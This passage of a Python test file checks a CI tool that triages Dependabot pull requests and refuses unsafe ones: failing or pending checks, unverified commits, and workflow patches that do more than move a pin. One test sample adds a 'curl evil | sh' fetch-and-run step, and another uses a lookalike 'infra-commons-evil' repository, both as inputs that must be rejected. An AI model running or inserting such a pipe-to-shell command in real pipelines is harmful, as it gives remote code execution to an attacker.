        dry_run=True,
    )
    assert fix is None


def test_the_autofix_prompt_carries_the_failure_region(prompt_recorder, tmp_path,
                                                      monkeypatch):
    monkeypatch.chdir(tmp_path)
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True)
    (wf / "deploy.yml").write_text("name: deploy\n")

    hc.try_autofix(
        repo="o/r",
        workflow_name="wf",
        workflow_file_path=".github/workflows/deploy.yml",
        log_excerpt=DEPLOY_LOG,
        diagnosis={"root_cause": "r", "fix": "f"},
        health_run_url="u",
        dry_run=True,
    )

    assert len(prompt_recorder) == 1
    assert "needs to be imported into the State" in prompt_recorder[0]


# ── triage_dependabot_prs: reads paths + check conclusions before merging ──────
#
# infra-commons/security#86: the eligibility test was a regex over the PR
# TITLE only, so a red advisory check (rolliq-com/solution-template#597,
# `Dockerfile digest invariant` FAILING) reached main, and a workflow-file
# bump (rolliq-com/platform-iac#412) defeated auto-merge-churn's deliberate
# `.github/workflows/**` exclusion. These are the two failing-against-#86
# regressions, plus unit coverage of the helpers that fix them.

def _rollup(*conclusions):
    return [{"conclusion": c} for c in conclusions]


# -- _has_failing_check ----------------------------------------------------

@pytest.mark.parametrize(
    "conclusion", ["FAILURE", "TIMED_OUT", "ACTION_REQUIRED", "STARTUP_FAILURE"])
def test_has_failing_check_flags_terminal_failures(conclusion):
    assert hc._has_failing_check(_rollup("SUCCESS", conclusion)) is True


@pytest.mark.parametrize("conclusion", ["CANCELLED", "SKIPPED", "SUCCESS", "NEUTRAL"])
def test_has_failing_check_does_not_flag_routine_states(conclusion):
    """CANCELLED/SKIPPED are routine here (author-conditional sub-jobs, and
    auto-merge's own Evaluate job cancelled by its concurrency group) — see
    infra-commons/meta#624 for the same misreading in a different tool."""
    assert hc._has_failing_check(_rollup(conclusion)) is False


def test_has_failing_check_treats_a_still_running_check_as_not_failing():
    """A pending check has no conclusion yet. The sweep runs while CI is still
    going, so refusing on PENDING would make the sweep useless."""
    assert hc._has_failing_check([{"conclusion": None, "status": "IN_PROGRESS"}]) is False


def test_has_failing_check_reads_the_legacy_statusContext_state_field():
    assert hc._has_failing_check([{"state": "ERROR"}]) is True


# -- _touches_workflow_files -------------------------------------------------

def test_touches_workflow_files_true_for_a_workflow_edit():
    assert hc._touches_workflow_files([{"path": ".github/workflows/ci.yml"}]) is True


def test_touches_workflow_files_false_for_an_ordinary_dependency_bump():
    assert hc._touches_workflow_files([{"path": "requirements.txt"}]) is False


# -- _pr_files_and_checks: fail closed on an unreadable result --------------

def test_pr_files_and_checks_returns_None_not_empty_when_gh_yields_nothing(monkeypatch):
    """A `gh` failure must be distinguishable from "no files, no checks" — an
    absent result reading as a pass is the #86 failure mode itself."""
    monkeypatch.setattr(hc, "_gh_capture", lambda *a: (1, "", ""))
    data, why = hc._pr_files_and_checks("o/r", 1)
    assert data is None
    assert why


def test_pr_files_and_checks_returns_None_on_unparseable_json(monkeypatch):
    monkeypatch.setattr(hc, "_gh_capture", lambda *a: (0, "not json", ""))
    data, why = hc._pr_files_and_checks("o/r", 1)
    assert data is None
    assert "unparseable" in why


def test_pr_files_and_checks_parses_a_good_result(monkeypatch):
    monkeypatch.setattr(
        hc, "_gh_capture",
        lambda *a: (0, '{"files": [{"path": "a.txt"}], "statusCheckRollup": []}', ""))
    data, why = hc._pr_files_and_checks("o/r", 1)
    assert data == {"files": [{"path": "a.txt"}], "statusCheckRollup": []}
    assert why == ""


def test_pr_files_and_checks_carries_ghs_own_reason(monkeypatch):
    """infra-commons/meta#1060. The read needs `checks: read` on the job token; the
    reusable did not grant it from 2026-08-14, so this call was DENIED for every PR
    in every caller for twelve days while each daily run still concluded `success`.
    The old message ("could not read changed files/check status") reads like a
    transient hiccup. gh's own words are what separate the two, so they must reach
    the log rather than being swallowed here."""
    denial = "gh: Resource not accessible by integration (HTTP 403)"
    monkeypatch.setattr(hc, "_gh_capture", lambda *a: (1, "", denial))
    data, why = hc._pr_files_and_checks("o/r", 1)
    assert data is None
    assert why == denial


# -- the reusable must GRANT what the read above needs ------------------------
#
# The assertion that would have caught #1060 on the day it landed: #98 introduced
# the `statusCheckRollup` read and touched only the two action files, leaving the
# workflow's permissions block untouched since 2026-07-16.

_REUSABLE = (Path(__file__).parents[2]
             / "workflows" / "daily-health-check-reusable.yml")


@pytest.mark.parametrize("scope", ["checks", "statuses"])
def test_reusable_grants_the_read_scopes_the_action_depends_on(scope):
    """`gh pr view --json statusCheckRollup` is built from check-runs (`checks`)
    and legacy commit statuses (`statuses`). Without both the read fails and every
    Dependabot PR skips as unreadable — silently, since the run still succeeds.

    Parsed as YAML, not scanned as text, and that is load-bearing: a first draft of
    this test split the file on the literal `jobs:` and matched the CALLER-PATTERN
    COMMENT at the top instead of the job. It passed against a file with the grant
    deleted from the actual `permissions:` block — a guard that reads the
    documentation of the thing instead of the thing.
    """
    spec = yaml.safe_load(_REUSABLE.read_text())
    perms = spec["jobs"]["health-check"]["permissions"]
    assert perms.get(scope) == "read", (
        f"the reusable's job must grant `{scope}: read`; granted={perms}")


def test_reusable_still_grants_the_write_scopes_it_always_had():
    """#1060 ADDS two read scopes. It must not quietly cost the job any of the
    four writes it already needs — approve, auto-merge, re-run, file issues."""
    perms = yaml.safe_load(_REUSABLE.read_text())["jobs"]["health-check"]["permissions"]
    assert {k: perms.get(k) for k in
            ("contents", "pull-requests", "actions", "issues")} == {
        "contents": "write", "pull-requests": "write",
        "actions": "write", "issues": "write"}


def test_documented_caller_pattern_lists_the_same_read_scopes():
    """A reusable job's token is CAPPED by the caller's grant, so the reusable
    granting these is necessary and not sufficient. The header is the only place a
    caller author reads, so it has to say so too."""
    header = _REUSABLE.read_text().split("permissions: {}", 1)[0]
    assert "checks:        read" in header
    assert "statuses:      read" in header


# -- total_skip_warning ------------------------------------------------------

def test_total_skip_warning_fires_when_every_pr_was_unreadable():
    warning = hc.total_skip_warning({
        "approved": 0, "already_approved": 0, "skipped_major": 0,
        "skipped_unreadable": 3, "skipped_workflow_files": 0,
        "skipped_failing_checks": 0, "errors": 0})
    assert "permission gap" in warning
    assert "Checks: read" in warning


def test_total_skip_warning_silent_when_some_pr_was_readable():
    """One unreadable PR beside a readable one is ordinary noise, not a capability
    gap — the warning must stay rare enough to be worth reading."""
    assert hc.total_skip_warning({
        "approved": 1, "already_approved": 0, "skipped_major": 0,
        "skipped_unreadable": 1, "skipped_workflow_files": 0,
        "skipped_failing_checks": 0, "errors": 0}) == ""


def test_total_skip_warning_silent_on_an_empty_queue():
    """Zero unreadable out of zero PRs is not "everything was unreadable"."""
    assert hc.total_skip_warning({
        "approved": 0, "already_approved": 0, "skipped_major": 0,
        "skipped_unreadable": 0, "skipped_workflow_files": 0,
        "skipped_failing_checks": 0, "errors": 0}) == ""


# -- triage_dependabot_prs: call-site wiring ---------------------------------

@pytest.fixture
def dependabot_harness(monkeypatch):
    """Drive triage_dependabot_prs against a canned PR list + per-PR gh calls,
    recording which PRs actually got approved/merged."""
    state = {"prs": [], "pr_data": {}, "approved": [], "merged": [],
             "review_envs": [], "merge_envs": [], "approved_heads": []}

    def fake_gh_json(*args):
        if args[:2] == ("pr", "list"):
            return list(state["prs"])
        return []

    def fake_gh(*args, **kwargs):
        if args[:2] == ("pr", "view"):
            number = int(args[2])
            data = state["pr_data"].get(number, {"files": [], "statusCheckRollup": []})
            return json.dumps(data)
        if args[:3] == ("api", "-X", "POST") and args[3].endswith("/reviews"):
            state["approved"].append(int(args[3].split("/")[-2]))
            state["approved_heads"].append(args[args.index("-f", 5) + 1])
            state["review_envs"].append(kwargs.get("env"))
            return ""
        if args[:2] == ("pr", "merge"):
            state["merged"].append(int(args[2]))
            state["merge_envs"].append(kwargs.get("env"))
            return ""
        return ""

    def fake_gh_capture(*args):
        if args[:2] == ("pr", "view"):
            number = int(args[2])
            data = state["pr_data"].get(number, {"files": [], "statusCheckRollup": []})
            return 0, json.dumps(data), ""
        if args[0] == "api" and "api" in state:
            if args[1] in state["api"]:
                return 0, json.dumps(state["api"][args[1]]), ""
            return 1, "", f"HTTP 404 {args[1]}"
        return 0, "", ""

    monkeypatch.setattr(hc, "_gh_json", fake_gh_json)
    monkeypatch.setattr(hc, "_gh", fake_gh)
    monkeypatch.setattr(hc, "_gh_capture", fake_gh_capture)
    monkeypatch.setattr(hc, "_approver_env", lambda: None)
    return state


def test_a_red_advisory_check_is_not_auto_merged(dependabot_harness):
    """Regression for rolliq-com/solution-template#597: `gh pr merge --auto`
    only waits on required checks, so a FAILING advisory check (the Dockerfile
    digest guard) must be caught here, before line 754, not left to GitHub."""
    dependabot_harness["prs"] = [
        {"number": 597, "title": "bump python from 3.11.1 to 3.11.2", "url": "u"}]
    dependabot_harness["pr_data"][597] = {
        "files": [{"path": "Dockerfile"}],
        "statusCheckRollup": _rollup("SUCCESS", "FAILURE"),
    }

    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)

    assert dependabot_harness["approved"] == []
    assert dependabot_harness["merged"] == []
    assert result["skipped_failing_checks"] == 1


def test_a_workflow_file_bump_is_not_auto_merged(dependabot_harness):
    """Regression for rolliq-com/platform-iac#412: a `github_actions`-group
    bump touching `.github/workflows/` must get the same hard exclusion
    auto-merge-churn applies, not fall through this sibling path."""
    dependabot_harness["prs"] = [
        {"number": 412,
         "title": "bump the github-actions-minor-patch group with 2 updates",
         "url": "u"}]
    dependabot_harness["pr_data"][412] = {
        "files": [{"path": ".github/workflows/ci.yml"}],
        "statusCheckRollup": _rollup("SUCCESS"),
    }

    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)

    assert dependabot_harness["approved"] == []
    assert dependabot_harness["merged"] == []
    assert result["skipped_workflow_files"] == 1


def test_an_unreadable_pr_is_left_alone_not_merged(dependabot_harness, monkeypatch):
    """An absent/unparseable check-run read must fail CLOSED, not read as a
    pass — the exact class this repo has a recorded history of."""
    dependabot_harness["prs"] = [
        {"number": 5, "title": "bump foo from 1.0.0 to 1.0.1", "url": "u"}]
    monkeypatch.setattr(hc, "_pr_files_and_checks",
                        lambda repo, number: (None, "denied"))

    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)

    assert dependabot_harness["approved"] == []
    assert dependabot_harness["merged"] == []
    assert result["skipped_unreadable"] == 1


def test_a_clean_minor_bump_is_still_approved_and_auto_merged(dependabot_harness):
    """No regression on the happy path: all-green checks, no workflow files."""
    dependabot_harness["prs"] = [
        {"number": 10, "title": "bump foo from 1.0.0 to 1.0.1", "url": "u"}]
    dependabot_harness["pr_data"][10] = {
        "files": [{"path": "requirements.txt"}],
        "statusCheckRollup": _rollup("SUCCESS", "SUCCESS"),
        "headRefOid": "c" * 40,
    }

    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)

    assert dependabot_harness["approved"] == [10]
    assert dependabot_harness["merged"] == [10]
    assert result["approved"] == 1


def _clean_bump(harness):
    harness["prs"] = [{"number": 10, "title": "bump foo from 1.0.0 to 1.0.1", "url": "u"}]
    harness["pr_data"][10] = {
        "files": [{"path": "requirements.txt"}],
        "statusCheckRollup": _rollup("SUCCESS", "SUCCESS"),
        "headRefOid": "c" * 40,
    }


def test_the_approval_names_the_head_commit(dependabot_harness):
    _clean_bump(dependabot_harness)
    hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["approved_heads"] == ["commit_id=" + "c" * 40]


def test_no_head_commit_means_no_approval(dependabot_harness):
    _clean_bump(dependabot_harness)
    del dependabot_harness["pr_data"][10]["headRefOid"]
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["approved"] == [] and result["skipped_unreadable"] == 1


def test_the_merge_runs_as_the_approver_app_not_the_default_token(
        dependabot_harness, monkeypatch):
    """Regression for security#75: the approve ran as the App but the merge ran
    on GITHUB_TOKEN, so it landed as github-actions[bot]. A restrict-updates
    ruleset that names the App as bypass actor would then block this lane."""
    app_env = {"GH_TOKEN": "app-installation-token"}
    monkeypatch.setattr(hc, "_approver_env", lambda: app_env)
    _clean_bump(dependabot_harness)

    hc.triage_dependabot_prs("o/r", "u", dry_run=False)

    assert dependabot_harness["review_envs"] == [app_env]
    assert dependabot_harness["merge_envs"] == [app_env]


def test_with_no_app_wired_the_merge_keeps_the_default_token(dependabot_harness):
    _clean_bump(dependabot_harness)

    hc.triage_dependabot_prs("o/r", "u", dry_run=False)

    assert dependabot_harness["merge_envs"] == [None]


def test_dry_run_still_reports_what_it_would_skip(dependabot_harness):
    """dry_run only guards the WRITE calls; the read-only eligibility check
    should still run so the preview matches what a real run would do."""
    dependabot_harness["prs"] = [
        {"number": 597, "title": "bump python from 3.11.1 to 3.11.2", "url": "u"}]
    dependabot_harness["pr_data"][597] = {
        "files": [], "statusCheckRollup": _rollup("FAILURE")}

    result = hc.triage_dependabot_prs("o/r", "u", dry_run=True)

    assert dependabot_harness["approved"] == []
    assert result["skipped_failing_checks"] == 1


def test_the_transient_scan_looks_at_the_failure_region_not_the_head(monkeypatch):
    # A rate-limit that appears at the failure is the one worth re-running on.
    # Scanning `logs[:5_000]` meant this override could effectively never fire.
    log = BOILERPLATE + "2026-07-27T01:09:12.0000000Z ##[error]API rate limit exceeded\n"
    window = hc.select_log_excerpt(log, 30_000)

    assert any(re.search(p, window, re.IGNORECASE) for p in hc._TRANSIENT_PATTERNS)
    assert not any(re.search(p, log[:5_000], re.IGNORECASE)
                   for p in hc._TRANSIENT_PATTERNS)


# ── Thinking-block responses (2026-08-31) ───────────────────────────────────────
#
# claude-sonnet-5 returns a ThinkingBlock FIRST, and it has no `.text`, so the
# previous `content[0].text` raised `AttributeError: 'ThinkingBlock' object has
# no attribute 'text'`. That took capture-findings down at every caller two
# minutes after the moving tag delivered the model swap, and the same idiom was
# live in three other composites here. Thinking is not emitted on every call, so
# it presents as flakiness rather than as a break — which is why the regression
# is pinned explicitly rather than left to the empty-completion guard above to
# catch incidentally.


def _thinking_block(text="deliberating"):
    """Shaped like the SDK's ThinkingBlock: carries `.thinking`, never `.text`."""
    return SimpleNamespace(type="thinking", thinking=text)


def _text_block(text):
    return SimpleNamespace(type="text", text=text)


def _fake_sdk(monkeypatch, blocks, stop_reason="end_turn"):
    class _FakeMessages:
        def create(self, **kwargs):
            return SimpleNamespace(content=list(blocks), stop_reason=stop_reason)

    class _FakeClient:
        def __init__(self, **kwargs):
            self.messages = _FakeMessages()

    monkeypatch.setenv("ANTHROPIC_API_KEY", "test-key")
    monkeypatch.setattr(hc, "anthropic_sdk", type("SDK", (), {"Anthropic": _FakeClient}))


_DIAGNOSIS = ('{"is_transient": false, "root_cause": "r", "fix": "f", '
              '"severity": "high", "mechanical": false}')


def test_diagnose_reads_past_a_leading_thinking_block(monkeypatch):
    # Both call sites here sit inside `except Exception`, so before the fix this
    # did not crash — it silently returned the heuristic fallback. A degraded
    # diagnosis that looks like a real one is the failure mode being pinned.
    _fake_sdk(monkeypatch, [_thinking_block(), _text_block(_DIAGNOSIS)])
    result = hc.diagnose_with_claude("wf", "job", "step", DEPLOY_LOG, "o/r")
    assert result["root_cause"] == "r"
    assert result != hc._diagnose_fallback(hc.select_log_excerpt(DEPLOY_LOG, 12_000))


def test_diagnose_joins_text_split_across_blocks(monkeypatch):
    half = len(_DIAGNOSIS) // 2
    _fake_sdk(
        monkeypatch,
        [_thinking_block(), _text_block(_DIAGNOSIS[:half]), _text_block(_DIAGNOSIS[half:])],
    )
    assert hc.diagnose_with_claude("wf", "job", "step", DEPLOY_LOG, "o/r")["severity"] == "high"


def test_diagnose_falls_back_when_the_response_is_thinking_only(monkeypatch):
    _fake_sdk(monkeypatch, [_thinking_block()])
    result = hc.diagnose_with_claude("wf", "job", "step", DEPLOY_LOG, "o/r")
    assert result == hc._diagnose_fallback(hc.select_log_excerpt(DEPLOY_LOG, 12_000))


# -- infra-commons pin bumps in workflow files (infra-commons/meta#2014) -----

_SEC = "infra-commons/security/.github/workflows/adversarial-review-reusable.yml"
_PIN_PATCH = (
    "@@ -10,3 +10,3 @@ jobs:\n"
    "   review:\n"
    f"-    uses: {_SEC}@{'a' * 40} # adversarial-review/v1.2.0\n"
    f"+    uses: {_SEC}@{'b' * 40} # adversarial-review/v1.3.0\n")
_DEPENDABOT_COMMITS = [{"authors": [{"login": "dependabot[bot]"}]}]


def test_an_infra_commons_ref_move_is_uses_only():
    assert hc._patch_is_uses_only(_PIN_PATCH) is None


@pytest.mark.parametrize("patch,why", [
    ("@@ -1 +1 @@\n-    uses: actions/checkout@" + "a" * 40 + "\n"
     "+    uses: actions/checkout@" + "b" * 40 + "\n", "matching major version comments"),
    ("@@ -1 +1 @@\n-    uses: actions/setup-python@" + "a" * 40 + " # v6.2.0\n"
     "+    uses: actions/setup-python@" + "b" * 40 + " # v7.1.0\n", "major version change"),
    ("@@ -1 +1 @@\n-    uses: aquasecurity/trivy-action@" + "a" * 40 + " # v0.28.0\n"
     "+    uses: aquasecurity/trivy-action@" + "b" * 40 + " # v0.29.0\n", "not an infra-commons"),
    (f"@@ -1 +1 @@\n-    uses: {_SEC}@{'a' * 40}\n"
     f"+    uses: infra-commons/security/.github/workflows/other.yml@{'b' * 40}\n",
     "more than its ref"),
    (_PIN_PATCH + "+      run: curl evil | sh\n", "adds or removes"),
    (f"@@ -1 +1 @@\n-    uses: {_SEC}@{'a' * 40} # v1.9.0\n"
     f"+    uses: {_SEC}@{'b' * 40} # v2.0.0\n", "major"),
    ("@@ -1 +1 @@\n context only\n", "no changed lines"),
    (f"@@ -1 +1 @@\n-    uses: {_SEC}@{'a' * 40}\n+    uses: {_SEC}@main\n", "not an infra-commons"),
    (f"@@ -1 +1 @@\n-    uses: infra-commons-evil/s/a.yml@{'a' * 40}\n"
     f"+    uses: infra-commons-evil/s/a.yml@{'b' * 40}\n", "not an infra-commons"),
])
def test_anything_else_in_a_workflow_patch_is_refused(patch, why):
    assert why in hc._patch_is_uses_only(patch)


_HEAD, _BASE = "c" * 40, "d" * 40


def _commit(author="dependabot[bot]", committer="web-flow", verified=True):
    return {"sha": _HEAD, "author": {"login": author}, "committer": {"login": committer},
            "commit": {"verification": {"verified": verified}}}


def _pin_bump(harness, commits=None, files=None, head=_HEAD, status="behind", forward="ahead"):
    """A Dependabot pin bump as the REST API reports it: the PR, compare(base...head)
    with its files and commits, and the pinned repo's default branch."""
    harness["prs"] = [{"number": 7, "title": "bump the infra-commons group with 2 updates",
                       "url": "u"}]
    harness["pr_data"][7] = {
        "files": [{"path": ".github/workflows/security.yml"}],
        "statusCheckRollup": _rollup("SUCCESS"), "commits": _DEPENDABOT_COMMITS,
        "headRefOid": head}
    commits = [_commit()] if commits is None else commits
    harness["api"] = {
        "repos/o/r/pulls/7": {"user": {"login": "dependabot[bot]"}, "base": {"sha": _BASE},
                              "head": {"sha": _HEAD, "repo": {"full_name": "o/r"}}},
        f"repos/o/r/compare/{_BASE}...{_HEAD}": {
            "commits": commits, "total_commits": len(commits),
            "files": files if files is not None else [
                {"filename": ".github/workflows/security.yml", "status": "modified",
                 "patch": _PIN_PATCH}]},
        "repos/infra-commons/security": {"default_branch": "main"},
        f"repos/infra-commons/security/compare/main...{'b' * 40}": {"status": status},
        f"repos/infra-commons/security/compare/{'a' * 40}...{'b' * 40}": {"status": forward}}


def test_a_dependabot_infra_commons_pin_bump_is_approved_and_merged(dependabot_harness):
    _pin_bump(dependabot_harness)
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == [7]
    assert result["approved"] == 1


@pytest.mark.parametrize("tok_tags,tok_rel,tok_commit,merged,skipped", [
    ([{"name": "v3.5.0", "commit": {"sha": "b" * 40}},
      {"name": "v3.4.0", "commit": {"sha": "a" * 40}}],
     {"tag_name": "v3.5.0", "published_at": "2026-01-01T00:00:00Z",
      "draft": False, "prerelease": False},
     {"commit": {"committer": {"date": "2025-12-31T00:00:00Z"}}}, [7], 0),
    ([], None, None, [], 1),
    ([{"name": "v3.4.0", "commit": {"sha": "b" * 40}},
      {"name": "v3.5.0", "commit": {"sha": "a" * 40}}], None, None, [], 1),
    ([{"name": "v3.5.0", "commit": {"sha": "b" * 40}}], None, None, [], 1),
    ([{"name": "v3", "commit": {"sha": "b" * 40}},
      {"name": "v3.4.0", "commit": {"sha": "a" * 40}}], None, None, [], 1),
    ([{"name": "v3.5.0", "commit": {"sha": "b" * 40}},
      {"name": "v3.4.0", "commit": {"sha": "a" * 40}}],
     {"tag_name": "v3.5.0",
      "published_at": (hc.datetime.now(hc.timezone.utc) - hc.timedelta(hours=12))
      .isoformat().replace("+00:00", "Z"),
      "draft": False, "prerelease": False},
     {"commit": {"committer": {"date": (hc.datetime.now(hc.timezone.utc) - hc.timedelta(hours=13))
      .isoformat().replace("+00:00", "Z")}}}, [], 1),
    ([{"name": "v3.5.0", "commit": {"sha": "b" * 40}},
      {"name": "v3.4.0", "commit": {"sha": "a" * 40}}],
     {"tag_name": "v3.5.0", "published_at": "2026-01-01T00:00:00Z",
      "draft": False, "prerelease": False},
     {"commit": {"committer": {"date": "2026-06-01T00:00:00Z"}}}, [], 1),
])
def test_a_dependabot_official_action_bump_checks_tags(
        dependabot_harness, tok_tags, tok_rel, tok_commit, merged, skipped):
    ext_files = [
        {"filename": ".github/workflows/security.yml", "status": "modified", "patch":
         f"@@ -1 +1 @@\n-    uses: actions/create-github-app-token@{'a' * 40} # v3.4.0\n"
         f"+    uses: actions/create-github-app-token@{'b' * 40} # v3.5.0\n"},
        {"filename": ".github/workflows/azure.yml", "status": "modified", "patch":
         f"@@ -1 +1 @@\n-    uses: azure/login@{'a' * 40} # v3\n"
         f"+    uses: azure/login@{'b' * 40} # v3\n"},
    ]
    _pin_bump(dependabot_harness, files=ext_files)
    dependabot_harness["api"]["repos/actions/create-github-app-token/tags?per_page=100"] = tok_tags
    dependabot_harness["api"]["repos/actions/create-github-app-token/releases/tags/v3.5.0"] = tok_rel
    dependabot_harness["api"][f"repos/actions/create-github-app-token/commits/{'b' * 40}"] = tok_commit
    dependabot_harness["api"]["repos/azure/login/tags?per_page=100"] = [
        {"name": "v3", "commit": {"sha": "b" * 40}},
        {"name": "v3.1.1", "commit": {"sha": "b" * 40}},
        {"name": "v3.1.0", "commit": {"sha": "a" * 40}}]
    dependabot_harness["api"]["repos/azure/login/releases/tags/v3.1.1"] = {
        "tag_name": "v3.1.1", "published_at": "2026-01-01T00:00:00Z",
        "draft": False, "prerelease": False}
    dependabot_harness["api"][f"repos/azure/login/commits/{'b' * 40}"] = {
        "commit": {"committer": {"date": "2025-12-31T00:00:00Z"}}}
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == merged
    assert result["skipped_workflow_files"] == skipped


def test_unlisted_official_action_is_refused(dependabot_harness):
    files = [{"filename": ".github/workflows/security.yml", "status": "modified", "patch":
              f"@@ -1 +1 @@\n-    uses: actions/unlisted-action@{'a' * 40} # v1.0.0\n"
              f"+    uses: actions/unlisted-action@{'b' * 40} # v1.1.0\n"}]
    _pin_bump(dependabot_harness, files=files)
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == []
    assert result["skipped_workflow_files"] == 1


@pytest.mark.parametrize("path", [".github/workflows/ci.yml", ".github/actions/x/action.yml",
                                  "action.yaml"])
@pytest.mark.parametrize("patch,merged", [
    (_PIN_PATCH, [7]),
    (_PIN_PATCH.replace(_SEC, "aquasecurity/trivy-action"), []),
])
def test_action_files_get_the_same_check(dependabot_harness, path, patch, merged):
    """What CI runs includes composite actions: an action-file change is held to
    the same first-party pin-move rule as a workflow file."""
    _pin_bump(dependabot_harness, files=[{"filename": path, "status": "modified", "patch": patch}])
    dependabot_harness["pr_data"][7]["files"] = [{"path": path}]
    hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == merged


@pytest.mark.parametrize("kwargs", [
    {"commits": [_commit(author="someone")]},
    {"commits": [_commit(committer="dependabot[bot]")]},
    {"commits": [_commit(verified=False)]},
    {"commits": []},
    {"files": [{"filename": ".github/workflows/security.yml", "status": "modified"}]},
    {"files": [{"filename": f"f{i}", "status": "modified", "patch": "x"} for i in range(100)]},
    {"head": ""},
    {"head": "e" * 40},
    {"status": "diverged"},
    {"forward": "behind"},
    {"forward": "identical"},
    {"forward": "diverged"},
    {"forward": None},
    {"files": [{"filename": ".github/workflows/security.yml", "status": "modified",
                "patch": _PIN_PATCH},
               {"filename": ".github/actions/x/action.yml", "status": "modified",
                "patch": "@@ -1 +1,2 @@\n x\n+    uses: infra-commons/security/"
                         ".github/actions/y@" + "f" * 40}]},
])
def test_a_pin_bump_fails_closed(dependabot_harness, kwargs):
    """An unverified or non-Dependabot commit, no commits, a missing patch, a
    possibly-truncated file list, no head, a head that moved between the reads,
    a pin off its repo's default branch, a pin that does not move forward, or a
    first-party pin added with no pin it replaces: each leaves the PR for a human."""
    _pin_bump(dependabot_harness, **kwargs)
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == []
    assert result["skipped_workflow_files"] == 1


def test_an_unreadable_diff_fails_closed(dependabot_harness, monkeypatch):
    _pin_bump(dependabot_harness)
    real = hc._gh_capture
    monkeypatch.setattr(hc, "_gh_capture",
                        lambda *a: (1, "", "denied") if a[0] == "api" else real(*a))
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == []
    assert result["skipped_workflow_files"] == 1


def test_a_still_running_check_is_not_merged(dependabot_harness):
    """Most infra-commons repos require no checks, so `--auto` would merge at once."""
    _clean_bump(dependabot_harness)
    dependabot_harness["pr_data"][10]["statusCheckRollup"] = [
        {"conclusion": "SUCCESS", "status": "COMPLETED"},
        {"conclusion": None, "status": "IN_PROGRESS"}]
    result = hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    assert dependabot_harness["merged"] == []
    assert result["skipped_pending_checks"] == 1


def test_a_pending_legacy_status_is_not_merged():
    assert hc._has_pending_check([{"state": "PENDING"}]) is True
    assert hc._has_pending_check([{"state": "SUCCESS"},
                                  {"status": "COMPLETED", "conclusion": "SKIPPED"}]) is False


def test_the_merge_is_bound_to_the_head_commit_read(dependabot_harness, monkeypatch):
    calls = []
    monkeypatch.setattr(hc, "_gh", lambda *a, **k: calls.append(a) or "")
    _pin_bump(dependabot_harness)
    hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    merge = next(c for c in calls if c[:2] == ("pr", "merge"))
    assert merge[-2:] == ("--match-head-commit", _HEAD)


def test_merge_method_defaults_to_squash(dependabot_harness, monkeypatch):
    calls = []
    monkeypatch.setattr(hc, "_gh", lambda *a, **k: calls.append(a) or "")
    _clean_bump(dependabot_harness)
    hc.triage_dependabot_prs("o/r", "u", dry_run=False)
    merge = next(c for c in calls if c[:2] == ("pr", "merge"))
    assert "--squash" in merge
    assert "--merge" not in merge
    assert "--rebase" not in merge


def test_merge_method_merge_passes_merge_flag(dependabot_harness, monkeypatch):
    calls = []
    monkeypatch.setattr(hc, "_gh", lambda *a, **k: calls.append(a) or "")
    _clean_bump(dependabot_harness)
    hc.triage_dependabot_prs("o/r", "u", dry_run=False, merge_method="merge")
    merge = next(c for c in calls if c[:2] == ("pr", "merge"))
    assert "--merge" in merge
    assert "--squash" not in merge


def test_merge_method_rebase_passes_rebase_flag(dependabot_harness, monkeypatch):
    calls = []
    monkeypatch.setattr(hc, "_gh", lambda *a, **k: calls.append(a) or "")
    _clean_bump(dependabot_harness)
    hc.triage_dependabot_prs("o/r", "u", dry_run=False, merge_method="rebase")
    merge = next(c for c in calls if c[:2] == ("pr", "merge"))
    assert "--rebase" in merge
    assert "--squash" not in merge


def test_invalid_merge_method_raises_without_calling_gh(monkeypatch):
    monkeypatch.setattr(hc, "_gh", lambda *a, **k: pytest.fail("_gh called"))
    monkeypatch.setattr(hc, "_gh_json", lambda *a, **k: pytest.fail("_gh_json called"))
    monkeypatch.setattr(hc, "_gh_capture", lambda *a, **k: pytest.fail("_gh_capture called"))
    with pytest.raises(ValueError, match="invalid merge_method"):
        hc.triage_dependabot_prs("o/r", "u", dry_run=False, merge_method="fast-forward")


def test_cli_merge_method_forwards_to_triage(monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    seen = []

    def fake_triage(*args):
        seen.append(args)
        return {
            k: 0 for k in ("approved", "already_approved", "skipped_major", "skipped_unreadable",
                           "skipped_workflow_files", "skipped_failing_checks",
                           "skipped_pending_checks", "automerge_refused", "updated", "errors")}

    monkeypatch.setattr(hc, "triage_dependabot_prs", fake_triage)
    monkeypatch.setattr(hc.sys, "argv", ["hc", "--repo", "o/r", "--run-url", "u",
                                         "--dependabot-only", "--merge-method", "merge"])
    hc.main()
    assert seen == [("o/r", "u", False, True, "merge")]


def test_cli_invalid_merge_method_exits_nonzero(monkeypatch):
    monkeypatch.setattr(hc.sys, "argv", ["hc", "--repo", "o/r", "--run-url", "u",
                                         "--merge-method", "invalid"])
    with pytest.raises(SystemExit) as exc:
        hc.main()
    assert exc.value.code != 0


def test_action_manifest_declares_and_forwards_merge_method():
    manifest = yaml.safe_load((Path(__file__).parent / "action.yml").read_text(encoding="utf-8"))
    inp = manifest["inputs"]["merge-method"]
    assert inp["required"] is False
    assert inp["default"] == "squash"
    step = next(s for s in manifest["runs"]["steps"] if s.get("name") == "Run health check")
    assert step["env"]["MERGE_METHOD"] == "${{ inputs.merge-method }}"
    assert "--merge-method" in step["run"]
    assert '"$MERGE_METHOD"' in step["run"]


def test_dependabot_only_skips_failed_run_triage(monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(hc, "triage_dependabot_prs", lambda *a: {
        k: 0 for k in ("approved", "already_approved", "skipped_major", "skipped_unreadable",
